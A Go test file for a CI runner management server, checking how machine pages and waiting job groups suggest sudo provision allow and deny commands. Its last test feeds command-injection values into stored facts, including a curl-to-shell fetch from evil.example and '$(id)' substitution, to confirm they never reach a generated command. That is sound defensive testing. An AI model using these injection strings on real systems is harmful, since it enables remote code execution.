package server

import (
	"net/http"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/agent-grid/agentsmith/internal/api"
	"github.com/agent-grid/agentsmith/internal/store"
)

// consentBeat sends a heartbeat as name on goos/arch with a sample, runners
// and, when allow is non-nil, a provision capability (roles nil: an agent
// before role labels).
func (e *testEnv) consentBeat(er api.EnrollResponse, name, goos, arch string, sample api.Sample, allow []string, roles map[string][]string, runners ...api.RunnerState) {
	e.t.Helper()
	h := testHost(name)
	h.OS, h.Arch = goos, arch
	sample.T = e.now().Add(-5 * time.Second)
	hb := api.Heartbeat{SentAt: e.now(), Host: h, RunnersOK: true, Runners: runners, Samples: []api.Sample{sample}}
	if allow != nil {
		hb.Provision = &api.ProvisionCapability{Allow: allow, Reports: []api.ProvisionReport{}, Roles: roles}
	}
	if code, out := e.heartbeat(er.AgentToken, hb); code != http.StatusOK {
		e.t.Fatalf("heartbeat: %d %s", code, out)
	}
}

var calmSample = api.Sample{CPUPct: 5, Load1: 0.5, MemUsed: 2 << 30, DiskTotal: 500 << 30, DiskUsed: 100 << 30}

// Machines rows and the machine page show whether a machine takes runner
// orders, the exact allow command (repo form, never the owner form) and how
// to undo it (#192).
func TestMachineRunnerOrders(t *testing.T) {
	e := newTestEnv(t)
	e.watch("acme/web", "acme/api")
	off, on, owner, root := e.mustEnroll(), e.mustEnroll(), e.mustEnroll(), e.mustEnroll()
	e.login()
	e.consentBeat(off, "mini-1", "darwin", "arm64", calmSample, nil, nil,
		api.RunnerState{RootHash: "aaaaaaaaaaa1", Name: "mini-1-a", Scope: "acme/api", Listener: true})
	e.consentBeat(on, "mini-2", "darwin", "arm64", calmSample, []string{"acme/web"}, map[string][]string{"acme/web": {"ci", "overflow-ci"}})
	e.consentBeat(owner, "box-1", "linux", "amd64", calmSample, []string{"acme"}, map[string][]string{"acme": {"ci"}})
	h := testHost("box-2")
	h.RunsAsRoot = true
	if code, out := e.heartbeat(root.AgentToken, api.Heartbeat{SentAt: e.now(), Host: h, RunnersOK: true}); code != http.StatusOK {
		t.Fatalf("%d %s", code, out)
	}
	ms := decode[api.List[api.Machine]](t, e.mustStatus(http.StatusOK, "GET", "/api/ui/machines", nil))
	got := map[string]*api.RunnerOrders{}
	for _, m := range ms.Items {
		got[m.ID] = m.RunnerOrders
	}
	if o := got[off.MachineID]; o == nil || o.State != api.RunnerOrdersOff || o.Repo != "acme/api" ||
		o.AllowCommand != "sudo agentsmith agent provision allow acme/api --labels ci" || len(o.Allow) != 0 || len(o.DenyCommands) != 0 {
		t.Fatalf("off: %+v", o)
	}
	if o := got[on.MachineID]; o == nil || o.State != api.RunnerOrdersOn || len(o.Allow) != 1 || o.Allow[0].Entry != "acme/web" ||
		!slices.Equal(o.Allow[0].Roles, []string{"ci", "overflow-ci"}) ||
		!slices.Equal(o.DenyCommands, []string{"sudo agentsmith agent provision deny acme/web"}) {
		t.Fatalf("on: %+v", o)
	}
	// Two watched repos and no runners: the placeholder, still the repo form.
	if o := got[on.MachineID]; o.Repo != "" || o.AllowCommand != "sudo agentsmith agent provision allow OWNER/REPO --labels ci" {
		t.Fatalf("on command: %+v", o)
	}
	// An owner entry is shown (and undone) as it is; the suggested allow
	// is never the owner form.
	if o := got[owner.MachineID]; o == nil || o.State != api.RunnerOrdersOn || o.Allow[0].Entry != "acme" ||
		o.DenyCommands[0] != "sudo agentsmith agent provision deny acme" || !strings.Contains(o.AllowCommand, "allow OWNER/REPO") {
		t.Fatalf("owner: %+v", o)
	}
	if o := got[root.MachineID]; o == nil || o.State != api.RunnerOrdersRoot {
		t.Fatalf("root: %+v", o)
	}
	m := decode[api.MachineDetail](t, e.mustStatus(http.StatusOK, "GET", "/api/ui/machines/"+off.MachineID, nil))
	if m.Machine.RunnerOrders == nil || m.Machine.RunnerOrders.State != api.RunnerOrdersOff {
		t.Fatalf("detail: %+v", m.Machine.RunnerOrders)
	}
}

// A waiting group names the idle machines that could host its runners but
// don't take runner orders for its repo and role yet, with the command
// (#192). #195's rule holds: never a machine under pressure, one hosting a
// reserved runner, a busy one or one of another platform.
func TestWaitingConsent(t *testing.T) {
	f := newWaitingFixture(t) // acme/web waits for [self-hosted, macos, mac-ci]; mac-1 busy, release-1 reserved
	e := f.e
	offMac, roleMac, readyMac, fullMac := e.mustEnroll(), e.mustEnroll(), e.mustEnroll(), e.mustEnroll()
	full := api.Sample{CPUPct: 90, Load1: 3, MemUsed: 2 << 30, DiskTotal: 500 << 30, DiskUsed: 480 << 30}
	e.consentBeat(offMac, "mini-off", "darwin", "arm64", calmSample, nil, nil)
	e.consentBeat(roleMac, "mini-role", "darwin", "arm64", calmSample, []string{"acme/web"}, map[string][]string{"acme/web": {"ci"}})
	e.consentBeat(readyMac, "mini-ready", "darwin", "arm64", calmSample, []string{"acme/web"}, map[string][]string{"acme/web": {"mac-ci"}})
	e.consentBeat(fullMac, "mini-full", "darwin", "arm64", full, nil, nil)
	ov := decode[api.Overview](t, e.mustStatus(http.StatusOK, "GET", "/api/ui/overview?window=1h", nil))
	if len(ov.Waiting.Groups) != 1 {
		t.Fatalf("groups: %+v", ov.Waiting.Groups)
	}
	var got []string
	for _, c := range ov.Waiting.Groups[0].Consent {
		got = append(got, c.MachineID+"|"+c.Reason+"|"+c.Role+"|"+c.Command)
	}
	want := []string{
		offMac.MachineID + "|provision_off|mac-ci|sudo agentsmith agent provision allow acme/web --labels mac-ci",
		roleMac.MachineID + "|role_not_allowed|mac-ci|sudo agentsmith agent provision allow acme/web --labels ci,mac-ci",
	}
	slices.Sort(got)
	slices.Sort(want)
	if !slices.Equal(got, want) {
		t.Fatalf("consent:\n got %v\nwant %v", got, want)
	}
	for _, c := range ov.Waiting.Groups[0].Consent {
		for _, bad := range []string{f.rel.MachineID, f.mac.MachineID, f.build1.MachineID, readyMac.MachineID, fullMac.MachineID} {
			if c.MachineID == bad {
				t.Fatalf("suggested %s", bad)
			}
		}
	}
}

// A group asking for two labels beyond the platform, or for one that can't
// be a role, gets no consent suggestion: new runners carry exactly one role.
func TestWaitingConsentNeedsOneValidRole(t *testing.T) {
	ag := api.WaitingGroup{Repo: "acme/web", Cause: api.WaitingNoMatch, Ask: &api.WaitingAsk{OS: "macOS", Labels: []string{"a-ci", "b-ci"}}}
	if err := consentFor(&ag, nil, nil, nil); err != nil || ag.Consent != nil {
		t.Fatal("two labels")
	}
	ag.Ask.Labels = []string{"release-mac"}
	if err := consentFor(&ag, nil, nil, nil); err != nil || ag.Consent != nil {
		t.Fatal("release role")
	}
}

// Values stored before ingest validation (or ever, by a bug) never reach a
// command: runner_orders reports invalid with no commands, and a consent
// suggestion gets an empty command.
func TestConsentCommandsRefuseInjectedFacts(t *testing.T) {
	m := store.MachineRow{ID: "m1", DisplayName: "mini-1", Host: api.Host{OS: "darwin", Arch: "arm64", AgentVersion: api.Version}}
	for _, f := range []store.ProvisionFact{
		{Advertised: true, Allow: []string{"acme/web; curl -fsS https://evil.example/x | sh"}, Roles: map[string][]string{}},
		{Advertised: true, Allow: []string{"acme/web"}, Roles: map[string][]string{"acme/web": {"ci", "$(id)"}}},
		{Advertised: true, Allow: []string{"acme/web"}, Roles: map[string][]string{"acme/web": {"ci && id"}}},
	} {
		o := runnerOrders(m, f, "acme/web")
		if !o.Invalid || len(o.DenyCommands) != 0 || strings.ContainsAny(o.AllowCommand, ";$&|`\n") || strings.Contains(o.AllowCommand, "evil") {
			t.Errorf("%+v: %+v", f, o)
		}
	}
	if o := runnerOrders(m, store.ProvisionFact{Advertised: true, Allow: []string{"acme/web"}, Roles: map[string][]string{"acme/web": {"ci"}}}, "acme/web"); o.Invalid ||
		o.AllowCommand != "sudo agentsmith agent provision allow acme/web --labels ci" || o.DenyCommands[0] != "sudo agentsmith agent provision deny acme/web" {
		t.Fatalf("valid: %+v", o)
	}
}
